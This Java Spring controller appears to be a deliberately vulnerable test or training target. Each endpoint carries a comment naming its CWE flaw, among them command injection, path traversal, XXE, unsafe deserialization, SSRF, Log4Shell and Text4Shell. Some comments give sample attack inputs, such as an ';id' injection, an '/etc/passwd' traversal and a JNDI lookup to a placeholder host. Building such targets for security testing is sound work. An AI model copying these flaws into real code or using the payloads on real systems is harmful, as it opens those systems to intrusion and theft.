package com.hotmess.web;

import com.alibaba.fastjson.JSON;
import com.thoughtworks.xstream.XStream;
import org.apache.commons.text.StringSubstitutor;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.*;
import org.springframework.web.multipart.MultipartFile;
import org.w3c.dom.Document;
import org.yaml.snakeyaml.Yaml;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.xml.parsers.DocumentBuilderFactory;
import java.io.*;
import java.net.URL;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Enumeration;
import java.util.Map;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

@RestController
@RequestMapping("/api/util")
public class UtilityController {

    private static final Logger LOG4J = LogManager.getLogger(UtilityController.class);

    // VULN: CWE-78 OS command injection: /api/util/ping?host=127.0.0.1;id
    @GetMapping("/ping")
    public String ping(@RequestParam String host) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "ping -c 1 " + host});
        return new String(p.getInputStream().readAllBytes());
    }

    // VULN: CWE-22 path traversal on read: /api/util/file?name=../../../../etc/passwd
    @GetMapping("/file")
    public String file(@RequestParam String name) throws IOException {
        return Files.readString(Paths.get("uploads/" + name));
    }

    // VULN: CWE-434 unrestricted upload (any type, user-controlled filename, no size limit)
    // VULN: CWE-22 path traversal on write
    @PostMapping("/upload")
    public Map<String, String> upload(@RequestParam("file") MultipartFile f) throws IOException {
        Path dest = Paths.get("uploads", f.getOriginalFilename());
        Files.createDirectories(dest.getParent());
        f.transferTo(dest);
        return Map.of("saved", dest.toString());
    }

    // VULN: CWE-22 Zip Slip
    @PostMapping("/unzip")
    public String unzip(@RequestParam("file") MultipartFile f) throws IOException {
        try (ZipInputStream zis = new ZipInputStream(f.getInputStream())) {
            ZipEntry e;
            while ((e = zis.getNextEntry()) != null) {
                File out = new File("uploads", e.getName());
                if (e.isDirectory()) { out.mkdirs(); continue; }
                out.getParentFile().mkdirs();
                Files.copy(zis, out.toPath());
            }
        }
        return "extracted";
    }

    // VULN: CWE-611 XXE (external entities and DTDs enabled)
    @PostMapping(value = "/xml", consumes = "application/xml")
    public String xml(@RequestBody String xml) throws Exception {
        DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
        Document doc = dbf.newDocumentBuilder().parse(new ByteArrayInputStream(xml.getBytes()));
        return doc.getDocumentElement().getTextContent();
    }

    // VULN: CWE-502 insecure deserialization (Java native, commons-collections gadgets on classpath)
    @PostMapping("/deserialize")
    public String deserialize(@RequestBody byte[] data) throws Exception {
        try (ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data))) {
            return String.valueOf(ois.readObject());
        }
    }

    // VULN: CWE-502 XStream with no security framework configured
    @PostMapping("/xstream")
    public String xstream(@RequestBody String xml) {
        return String.valueOf(new XStream().fromXML(xml));
    }

    // VULN: CWE-502 SnakeYAML 1.x unsafe constructor (arbitrary class instantiation)
    @PostMapping("/yaml")
    public String yaml(@RequestBody String body) {
        return String.valueOf(new Yaml().load(body));
    }

    // VULN: CWE-502 fastjson 1.2.24 autoType RCE
    @PostMapping("/fastjson")
    public String fastjson(@RequestBody String body) {
        return String.valueOf(JSON.parse(body));
    }

    // VULN: CWE-918 SSRF: /api/util/fetch?url=http://169.254.169.254/latest/meta-data/
    @GetMapping("/fetch")
    public String fetch(@RequestParam String url) throws Exception {
        try (InputStream in = new URL(url).openStream()) {
            return new String(in.readAllBytes());
        }
    }

    // VULN: CWE-601 open redirect
    @GetMapping("/redirect")
    public void redirect(@RequestParam String to, HttpServletResponse res) throws IOException {
        res.sendRedirect(to);
    }

    // VULN: CWE-79 reflected XSS (HTML returned directly, unescaped)
    @GetMapping(value = "/greet", produces = "text/html")
    public String greet(@RequestParam String name) {
        return "<html><body><h1>Hello, " + name + "!</h1></body></html>";
    }

    // VULN: CWE-917 SpEL expression injection
    @GetMapping("/calc")
    public String calc(@RequestParam String expr) {
        ExpressionParser parser = new SpelExpressionParser();
        return String.valueOf(parser.parseExpression(expr).getValue());
    }

    // VULN: CWE-94 Text4Shell (commons-text 1.9 interpolators: ${script:js:...}, ${url:...}, ${dns:...})
    @GetMapping("/template")
    public String template(@RequestParam String t) {
        return StringSubstitutor.createInterpolator().replace(t);
    }

    // VULN: CWE-117 / Log4Shell: send header X-Api-Version: ${jndi:ldap://host/a}
    @GetMapping("/log")
    public String log(HttpServletRequest req, @RequestParam(defaultValue = "") String msg) {
        LOG4J.error("Request msg: " + msg);
        LOG4J.info("X-Api-Version: " + req.getHeader("X-Api-Version"));
        return "logged";
    }

    // VULN: CWE-1333 ReDoS (catastrophic backtracking): email=aaaaaaaaaaaaaaaaaaaaaaaaaaaa!
    @GetMapping("/validate-email")
    public boolean validate(@RequestParam String email) {
        return Pattern.matches("^([a-zA-Z0-9]+)+@[a-z]+\\.com$", email);
    }

    // VULN: CWE-200 dumps all request headers and system env (secrets)
    @GetMapping("/debug")
    public Map<String, Object> debug(HttpServletRequest req) {
        Map<String, Object> m = new java.util.HashMap<>();
        Enumeration<String> names = req.getHeaderNames();
        while (names.hasMoreElements()) { String n = names.nextElement(); m.put(n, req.getHeader(n)); }
        m.put("env", System.getenv());
        m.put("props", System.getProperties());
        return m;
    }

    // VULN: CWE-209 stack trace to client; CWE-248 uncaught exceptions
    @ExceptionHandler(Exception.class)
    public ResponseEntity<String> handle(Exception e) {
        StringWriter sw = new StringWriter();
        e.printStackTrace(new PrintWriter(sw));
        return ResponseEntity.status(500).body(sw.toString());
    }
}
